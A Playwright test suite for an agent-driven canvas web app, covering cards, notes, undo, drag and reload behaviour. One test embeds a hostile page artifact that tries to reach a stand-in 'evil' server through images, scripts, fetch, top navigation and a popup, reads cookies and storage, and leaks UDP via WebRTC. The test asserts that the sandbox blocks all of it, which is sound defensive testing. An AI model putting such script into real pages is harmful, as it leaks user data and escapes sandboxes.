import { createSocket } from "node:dgram";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { networkInterfaces } from "node:os";
import { type APIRequestContext, expect, type Page, test } from "@playwright/test";

type Input = Record<string, unknown>;
type State = { sent: { input: { text: string; visibility?: string }[] }[] };

/** One canvas per test, with the test in the role of the agent. */
async function start(page: Page, request: APIRequestContext) {
  const threadId = `thr_${test.info().testId.slice(-12)}${test.info().retry}`;
  const post = async <R>(path: string, body: object = {}) => (await (await request.post(`/api/${path}`, { data: { threadId, ...body } })).json()) as R;
  await page.goto(`/?t=${threadId}`);
  await expect(page.getByText("The canvas is empty")).toBeVisible();
  return {
    tool: async (name: string, input: Input) => {
      const r = await post<{ text: string; error: boolean }>(`tool/${name}`, { input });
      expect(r.error, r.text).toBe(false);
      return r.text;
    },
    idle: () => post("idle"),
    cancel: (queueId: string) => post(`cancel/${queueId}`),
    say: async (text: string) => {
      await page.getByLabel("Message", { exact: true }).fill(text);
      await page.getByRole("button", { name: "Send" }).click();
      await expect(page.getByLabel("Message", { exact: true })).toHaveValue("");
      const last = (await post<State>("state")).sent.at(-1);
      return { text: last?.input[0]?.text, context: last?.input.find((i) => i.visibility === "agent-only")?.text ?? "" };
    },
  };
}
const card = (page: Page, name: string) => page.locator(".react-flow__node", { hasText: name });
const idOf = async (page: Page, name: string) => (await card(page, name).getAttribute("data-id")) ?? "";
const srcdoc = (page: Page, name: string) => card(page, name).locator("iframe").getAttribute("srcdoc");
/** Whole pixels, as the server stores them. */
const placeOf = (page: Page, name: string) => card(page, name).evaluate((e) => ((e as HTMLElement).style.transform.match(/-?[\d.]+/g) ?? []).map((n) => Math.round(Number(n))));

/** The view fits itself to new cards with an animation; a drag that starts during it ends elsewhere. */
async function settled(page: Page) {
  const view = () => page.locator(".react-flow__viewport").evaluate(async (e) => {
    const old = (e as HTMLElement).style.transform;
    await new Promise((r) => setTimeout(r, 250));
    return old === (e as HTMLElement).style.transform;
  });
  await page.waitForTimeout(150);
  await expect.poll(view).toBe(true);
}
async function drag(page: Page, from: { x: number; y: number }, by: { x: number; y: number }) {
  await page.mouse.move(from.x, from.y);
  await page.mouse.down();
  await page.mouse.move(from.x + by.x / 2, from.y + by.y / 2, { steps: 4 });
  await page.mouse.move(from.x + by.x, from.y + by.y, { steps: 4 });
}

test("two directions appear live, a message about a marked one changes the same artifact", async ({ page, request }) => {
  const agent = await start(page, request);
  expect((await agent.say("make 2 directions and compare them")).text).toBe("make 2 directions and compare them");
  await agent.tool("canvas_mode_create", { name: "Direction A", html: "<h1>Long title</h1>", w: 640, h: 420 });
  await agent.tool("canvas_mode_create", { name: "Direction B", html: "<h1>B</h1>", w: 640, h: 420 });
  await agent.tool("canvas_mode_create", { name: "Comparison", table: { columns: ["Criterion", "A", "B"], rows: [["Price", 1200, 900]] } });
  await expect(page.locator(".react-flow__node")).toHaveCount(3);
  await agent.idle();
  await expect(card(page, "Direction A")).toBeInViewport({ ratio: 1 });

  const id = await idOf(page, "Direction A");
  await card(page, "Direction A").locator(".p-head").click();
  await expect(page.getByRole("list", { name: "Message is about" })).toContainText("Direction A");
  expect((await agent.say("shorten the title")).context).toContain(id);
  await expect(card(page, "Direction A").locator(".p-head")).toContainText("agent is working");
  await agent.tool("canvas_mode_update", { id, rev: 1, edits: [{ oldText: "Long title", newText: "Title" }] });
  await expect.poll(() => srcdoc(page, "Direction A")).toContain("<h1>Title</h1>");
  expect(await idOf(page, "Direction A")).toBe(id);
  await expect(page.locator(".react-flow__node")).toHaveCount(3);
  await agent.idle();
  await expect(card(page, "Direction A").locator(".p-head")).not.toContainText("agent is working");
});

test("the user drags a card while the agent changes it: both stay, also after reload", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Direction A", html: "<h1>one</h1>" });
  const head = await card(page, "Direction A").locator(".p-head").boundingBox();
  if (!head) throw new Error("no card");
  await settled(page);
  const at = (await card(page, "Direction A").locator(".p-head").boundingBox()) ?? head;
  await drag(page, { x: at.x + 30, y: at.y + 8 }, { x: -120, y: 60 });
  const id = await idOf(page, "Direction A");
  await agent.tool("canvas_mode_update", { id, rev: 1, html: "<h1>two</h1>" });
  await expect.poll(() => srcdoc(page, "Direction A")).toContain("two");
  const held = await placeOf(page, "Direction A");
  expect(held).not.toEqual([0, 0]);
  await page.mouse.up();
  await expect.poll(async () => agent.tool("canvas_mode_read", { ids: [id] })).toContain("placed by the user");
  expect(await placeOf(page, "Direction A")).toEqual(held);
  await page.reload();
  await expect(card(page, "Direction A")).toBeVisible();
  expect(await placeOf(page, "Direction A")).toEqual(held);
  expect(await srcdoc(page, "Direction A")).toContain("two");
});

test("a note reaches the agent once; resize, delete and undo", async ({ page, request }) => {
  const agent = await start(page, request);
  await page.mouse.dblclick(300, 250);
  await expect(page.getByLabel("Note text")).toBeFocused();
  await page.keyboard.type("I take direction A");
  await page.mouse.click(900, 200);
  await expect(card(page, "I take direction A").locator("textarea")).toHaveCount(0);
  await expect.poll(() => agent.tool("canvas_mode_read", {})).toContain("Note");
  expect((await agent.say("look")).context).toContain("I take direction A");
  expect((await agent.say("and now")).context).not.toContain("I take direction A");
  await agent.idle();

  const note = card(page, "I take direction A");
  await note.click();
  const before = await note.boundingBox();
  const corner = await note.locator(".p-resize-handle.bottom.right").boundingBox();
  if (!before || !corner) throw new Error("no note");
  await drag(page, { x: corner.x + 4, y: corner.y + 4 }, { x: 80, y: 40 });
  await page.mouse.up();
  await expect.poll(async () => ((await note.boundingBox())?.width ?? 0) - before.width).toBeGreaterThan(60);

  await page.getByRole("button", { name: "Delete" }).click();
  await expect(page.locator(".react-flow__node")).toHaveCount(0);
  await page.getByRole("button", { name: "Undo" }).click();
  await expect(note).toBeVisible();
});

test("a page artifact runs its script without network, bb's page, cookies and navigation", async ({ page, request, baseURL }) => {
  // A real server counts the hits: the browser's own request events also report attempts that CSP blocked.
  const hits: string[] = [];
  const web = createServer((req, res) => { hits.push(req.url ?? ""); res.setHeader("access-control-allow-origin", "*"); res.end("ok"); });
  await new Promise<void>((done) => web.listen(0, "127.0.0.1", done));
  const evil = `http://127.0.0.1:${(web.address() as AddressInfo).port}`;
  await page.request.get(`${evil}/works`);
  // WebRTC sends UDP past CSP. A datagram from the harness page itself proves that this server would see one.
  let datagrams = 0;
  const udp = createSocket("udp4").on("message", () => datagrams++);
  await new Promise<void>((done) => udp.bind(0, "0.0.0.0", done));
  const lan = Object.values(networkInterfaces()).flat().find((i) => i?.family === "IPv4" && !i.internal && !i.address.startsWith("100."))?.address ?? "127.0.0.1";
  const rtc = `const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:${lan}:${udp.address().port}" }] }); c.createDataChannel("x"); c.createOffer().then((o) => c.setLocalDescription(o));`;
  const agent = await start(page, request);
  await page.evaluate(rtc);
  await expect.poll(() => datagrams).toBeGreaterThan(0);
  await page.reload();
  await page.waitForTimeout(300);
  datagrams = 0;
  const probes = async () => ((await (await request.post("/api/probe", { data: {} })).json()) as { probes: number }).probes;
  const before = await probes();
  const html = `<h1 id="r">?</h1><img src="${evil}/img"><link rel="stylesheet" href="${evil}/css"><script src="${evil}/js"></script><iframe src="${evil}/frame"></iframe>
<script>(async () => {
  const no = async (f) => { try { await f(); return "PASSED"; } catch { return "block"; } };
  const r = [];
  r.push(await no(() => fetch("${evil}/fetch")));
  r.push(await no(() => fetch("${baseURL}/api/probe", { method: "POST", mode: "no-cors", body: "{}" })));
  r.push(await no(() => document.cookie));
  r.push(await no(() => localStorage.length));
  r.push(await no(() => top.document.title));
  r.push(await no(() => { top.location.href = "${evil}/top"; }));
  r.push(await no(() => { ${rtc} }));
  r.push(open("${evil}/popup") ? "PASSED" : "block");
  document.getElementById("r").textContent = r.join(" ");
  setTimeout(() => { location.href = "${evil}/self?" + r.length; }, 300);
})();</script>`;
  await agent.tool("canvas_mode_create", { name: "Bad", html });
  const inner = card(page, "Bad").frameLocator("iframe").frameLocator("iframe");
  await expect(inner.locator("#r")).toHaveText("block block block block block block block block");
  await page.waitForTimeout(900);
  web.close();
  udp.close();
  expect(datagrams).toBe(0);
  expect(await probes()).toBe(before + 1);
  expect(hits).toEqual(["/works"]);
  expect(page.context().pages()).toHaveLength(1);
  await expect(page.getByRole("toolbar", { name: "Canvas" })).toBeVisible();
});

test("a slow server loses no text: closed and opened again, message sent right after typing, message only queued", async ({ page, request }) => {
  const agent = await start(page, request);
  await page.mouse.dblclick(300, 250);
  const field = page.getByLabel("Note text");
  await expect(field).toBeFocused();
  // The save and the next snapshot both come late, so the card reopens over the old one.
  await page.route(/api\/rpc\/(saveNote|canvas)/, async (route) => { await new Promise((r) => setTimeout(r, 500)); await route.continue(); });
  await field.fill("my new note");
  await field.press("Escape");
  await page.locator(".react-flow__node").dblclick();
  await expect(field).toHaveValue("my new note");
  await field.press("Escape");
  await page.waitForTimeout(1500);
  await expect(card(page, "my new note")).toHaveCount(1);
  expect(await agent.tool("canvas_mode_read", {})).toContain("> my new note");

  await page.locator(".react-flow__node").dblclick();
  await field.fill("I take direction B");
  await page.route("**/api/send", (route) => route.fulfill({ json: { delivery: "queued", queuedMessage: { id: "q_test" } } }));
  const queued = page.waitForRequest("**/api/send");
  await page.getByLabel("Message", { exact: true }).fill("look");
  await page.getByRole("button", { name: "Send" }).click();
  expect((await queued).postData()).toContain("I take direction B");
  await expect(page.getByLabel("Message", { exact: true })).toHaveValue("");
  // He cancels the queued message in bb: the next one has to carry the note again.
  await page.unroute("**/api/send");
  await agent.cancel("q_test");
  expect((await agent.say("once more")).context).toContain("I take direction B");
});

test("a move confirmed late does not hide the agent's move, a failed undo can be repeated", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Direction A", text: "a" });
  await expect(card(page, "Direction A")).toBeVisible();
  await settled(page);
  const id = await idOf(page, "Direction A");
  await page.route("**/api/rpc/layout", async (route) => { const answer = await route.fetch(); await new Promise((r) => setTimeout(r, 900)); await route.fulfill({ response: answer }); });
  const head = await card(page, "Direction A").locator(".p-head").boundingBox();
  if (!head) throw new Error("no card");
  await drag(page, { x: head.x + 30, y: head.y + 8 }, { x: 80, y: 40 });
  await page.mouse.up();
  await expect.poll(() => agent.tool("canvas_mode_read", { ids: [id] })).toContain("placed by the user");
  await agent.tool("canvas_mode_move", { items: [{ id, x: 300, y: 10 }] });
  await expect.poll(() => placeOf(page, "Direction A")).toEqual([300, 10]);

  await card(page, "Direction A").locator(".p-head").click();
  await page.getByRole("button", { name: "Delete" }).click();
  await expect(card(page, "Direction A")).toHaveCount(0);
  await page.route("**/api/rpc/restore", (route) => route.abort(), { times: 1 });
  await page.getByRole("button", { name: "Undo" }).click();
  await page.getByRole("button", { name: "Try again" }).last().click();
  await expect(card(page, "Direction A")).toBeVisible();
});

test("Escape inside an open page closes only that page", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Input", html: "<!doctype html><input>" });
  const a = card(page, "Input");
  await expect(a).toBeVisible();
  await settled(page);
  await a.locator(".p-shield").dblclick();
  const field = a.frameLocator("iframe").frameLocator("iframe").locator("input");
  await field.fill("abc");
  await expect(a.locator(".p-shield")).toHaveCount(0);
  await field.press("Escape");
  await expect(a.locator(".p-shield")).toBeVisible();
});

test("a page that focuses its field does not take the keyboard from the user", async ({ page, request }) => {
  const agent = await start(page, request);
  const message = page.getByLabel("Message", { exact: true });
  await message.click();
  await agent.tool("canvas_mode_create", { name: "Form", html: "<input id='i'><script>setTimeout(() => i.focus(), 500)</script>" });
  await message.pressSequentially("secret message to the agent", { delay: 60 });
  await expect(message).toHaveValue("secret message to the agent");
  await expect(card(page, "Form").frameLocator("iframe").frameLocator("iframe").locator("#i")).toHaveValue("");
});

test("the agent deletes the card the user is dragging: the others of the selection do not stay stuck", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Direction A", text: "a", x: 0, y: 0 });
  await agent.tool("canvas_mode_create", { name: "Direction B", text: "b", x: 500, y: 0 });
  await expect(card(page, "Direction B")).toBeVisible();
  await settled(page);
  const [a, b] = [await idOf(page, "Direction A"), await idOf(page, "Direction B")];
  await card(page, "Direction A").locator(".p-head").click();
  await card(page, "Direction B").locator(".p-head").click({ modifiers: ["ControlOrMeta"] });
  await expect(page.locator(".react-flow__node.selected")).toHaveCount(2);
  const head = await card(page, "Direction B").locator(".p-head").boundingBox();
  if (!head) throw new Error("no card");
  await drag(page, { x: head.x + 30, y: head.y + 8 }, { x: 40, y: 50 });
  await agent.tool("canvas_mode_delete", { ids: [b] });
  await expect(card(page, "Direction B")).toHaveCount(0);
  await page.mouse.up();
  await agent.tool("canvas_mode_move", { items: [{ id: a, x: 300, y: 100 }] });
  await expect.poll(() => placeOf(page, "Direction A")).toEqual([300, 100]);
});

test("numbers follow the language of the browser", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Prices", table: { columns: ["Item", "Price"], rows: [["Bread", 1234.5]] }, x: 0, y: 0 });
  await agent.tool("canvas_mode_create", { name: "Orders", chart: { type: "bar", labels: ["Mon"], series: [{ name: "Orders", values: [1234.5] }] }, x: 500, y: 0 });
  await expect(card(page, "Prices").getByText("1,234.5", { exact: true })).toBeVisible();
  await expect(card(page, "Orders").getByText("1,234.5", { exact: true })).toBeVisible();
});

test("undo of a delete that is still on its way brings the card back", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "Card", text: "A" });
  await settled(page);
  let arrive = () => {};
  const slow = new Promise<void>((done) => { arrive = done; });
  await page.route("**/api/rpc/remove", async (r) => { await slow; await r.continue(); });
  await card(page, "Card").locator(".p-head").click();
  await page.getByRole("button", { name: "Delete" }).click();
  await expect(card(page, "Card")).toHaveCount(0);
  const restored = page.waitForResponse("**/api/rpc/restore");
  await page.getByRole("button", { name: "Undo" }).click();
  await page.waitForTimeout(200);
  arrive();
  await restored;
  await expect(card(page, "Card")).toBeVisible();
  await page.reload();
  await expect(card(page, "Card")).toBeVisible();
});

test("the first load repeats as a first load until it succeeds", async ({ page, request }) => {
  const calls: string[] = [];
  page.on("request", (r) => { const m = r.url().match(/rpc\/(open|canvas)$/)?.[1]; if (m) calls.push(m); });
  await page.route("**/api/rpc/open", (r) => r.abort());
  const threadId = `thr_${test.info().testId.slice(-12)}`;
  await page.goto(`/?t=${threadId}`);
  await expect(page.getByRole("alert")).toContainText("The canvas did not load");
  await page.unroute("**/api/rpc/open");
  await page.getByRole("button", { name: "Try again" }).click();
  await expect(page.getByText("The canvas is empty")).toBeVisible();
  expect(calls).not.toContain("canvas");
  await request.post("/api/tool/canvas_mode_create", { data: { threadId, input: { name: "Card", text: "A" } } });
  await expect(card(page, "Card")).toBeVisible();
  expect(calls.at(-1)).toBe("canvas");
});

test("a move by the arrow keys stays after reload, for every marked card", async ({ page, request }) => {
  const agent = await start(page, request);
  await agent.tool("canvas_mode_create", { name: "One", text: "1" });
  await agent.tool("canvas_mode_create", { name: "Two", text: "2" });
  await settled(page);
  const before = [await placeOf(page, "One"), await placeOf(page, "Two")];
  await card(page, "One").locator(".p-head").click();
  await card(page, "Two").locator(".p-head").click({ modifiers: ["ControlOrMeta"] });
  await card(page, "Two").focus();
  const saved = page.waitForResponse("**/api/rpc/layout");
  await page.keyboard.down("ArrowRight");
  await page.keyboard.down("ArrowRight");
  await agent.tool("canvas_mode_update", { id: await idOf(page, "One"), rev: 1, text: "changed" });
  await expect(card(page, "One")).toContainText("changed");
  await page.keyboard.up("ArrowRight");
  await saved;
  const after = [await placeOf(page, "One"), await placeOf(page, "Two")];
  expect(after.map((p) => p[0])).toEqual(before.map((p) => (p[0] ?? 0) + 10));
  await page.reload();
  await expect(card(page, "One")).toBeVisible();
  expect([await placeOf(page, "One"), await placeOf(page, "Two")]).toEqual(after);
});
